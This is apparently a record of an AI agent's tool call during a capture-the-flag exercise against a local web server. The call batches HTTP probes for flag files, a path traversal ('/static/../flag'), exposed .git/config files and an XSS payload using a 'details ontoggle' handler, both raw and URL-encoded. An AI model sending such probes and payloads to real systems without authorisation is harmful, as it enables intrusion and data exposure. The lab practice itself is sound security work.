# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"exclude-code":"404","fuzztag":true,"max-body-size":512,"max-requests":20,"timeout":10,"url":"http://127.0.0.1:32955{{params(p)}}","variables":{"p":["/static/css/style.css","/static/flag.txt","/static/flag","/static/../flag","/static/.git/config","/.git/config","/static/assets/","/page?name=\u003cdetails+open+ontoggle=alert('XSS')\u003e","/page?name=%3Cdetails%20open%20ontoggle%3Dalert(%27XSS%27)%3E","/flag?"]}},"identifier":"probe_static_and_flag"}
```

